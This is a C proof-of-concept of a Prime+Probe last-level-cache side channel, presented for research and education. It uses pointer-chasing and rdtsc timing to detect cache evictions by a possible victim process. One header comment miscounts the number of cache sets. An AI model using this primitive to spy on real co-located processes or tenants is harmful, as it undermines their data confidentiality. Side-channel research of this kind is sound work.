/*
 * Prime+Probe proof-of-concept
 *
 * Detects LLC cache set occupancy changes:
 *   1. PRIME: fill target cache sets with attacker data
 *   2. Wait for victim to potentially evict those lines
 *   3. PROBE: re-access and measure timing — slow = victim evicted our line
 *
 * For research/educational use only.
 * Compile: gcc -O0 -o prime_probe prime_probe.c
 * Run:     ./prime_probe [threshold_cycles] [iterations]
 */

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <x86intrin.h>

/* Typical LLC: 8-way 4MB = 65536 sets × 64B lines */
#define LLC_SIZE        (4 * 1024 * 1024)
#define LLC_ASSOC       8
#define CACHE_LINE      64
#define NUM_SETS        (LLC_SIZE / (LLC_ASSOC * CACHE_LINE))
#define PROBE_SIZE      (LLC_ASSOC * NUM_SETS * CACHE_LINE)

#define DEFAULT_THRESHOLD 200
#define DEFAULT_ITERATIONS 100000

static inline uint64_t rdtsc_begin(void) {
    uint32_t lo, hi;
    __asm__ __volatile__("mfence\nlfence\nrdtsc\nlfence"
                         : "=a"(lo), "=d"(hi));
    return ((uint64_t)hi << 32) | lo;
}

static inline uint64_t rdtsc_end(void) {
    uint32_t lo, hi;
    __asm__ __volatile__("rdtscp\nlfence" : "=a"(lo), "=d"(hi) :: "ecx");
    return ((uint64_t)hi << 32) | lo;
}

/* Traverse linked list to evict/access all LLC sets */
static uint64_t traverse(char **head) {
    uint64_t t0 = rdtsc_begin();
    char *p = *head;
    while (p) p = *(char **)p;
    uint64_t t1 = rdtsc_end();
    (void)p;
    return t1 - t0;
}

int main(int argc, char *argv[]) {
    uint64_t threshold = DEFAULT_THRESHOLD;
    int iterations = DEFAULT_ITERATIONS;

    if (argc > 1) threshold = (uint64_t)atoi(argv[1]);
    if (argc > 2) iterations = atoi(argv[2]);

    /* Allocate eviction buffer spanning multiple LLC sets */
    char *buf = (char *)aligned_alloc(CACHE_LINE, PROBE_SIZE);
    if (!buf) { perror("aligned_alloc"); return 1; }
    memset(buf, 0, PROBE_SIZE);

    /* Build linked list: buf[0] → buf[CACHE_LINE] → buf[2*CACHE_LINE] → ... */
    size_t num_lines = PROBE_SIZE / CACHE_LINE;
    for (size_t i = 0; i < num_lines - 1; i++) {
        *(char **)(buf + i * CACHE_LINE) = buf + (i + 1) * CACHE_LINE;
    }
    *(char **)(buf + (num_lines - 1) * CACHE_LINE) = NULL;
    char **head = (char **)buf;

    uint64_t evictions = 0;
    fprintf(stderr, "[prime_probe] threshold=%lu iterations=%d probe_size=%zuMB\n",
            threshold, iterations, PROBE_SIZE / (1024 * 1024));

    for (int i = 0; i < iterations; i++) {
        /* PRIME: fill LLC sets */
        traverse(head);

        /* Wait for potential victim */
        struct timespec ts = {0, 100};
        nanosleep(&ts, NULL);

        /* PROBE: measure traversal time */
        uint64_t cycles = traverse(head);

        if (cycles > threshold * num_lines / 100) {
            evictions++;
            printf("EVICT cycles=%-8lu i=%d\n", cycles, i);
        }

        if (i % 10000 == 0 && i > 0) {
            fprintf(stderr, "  [%d] evictions=%lu rate=%.2f%%\n",
                    i, evictions, 100.0 * evictions / i);
        }
    }

    fprintf(stderr, "RESULT: evictions=%lu rate=%.2f%%\n",
            evictions, 100.0 * evictions / iterations);
    free(buf);
    return 0;
}
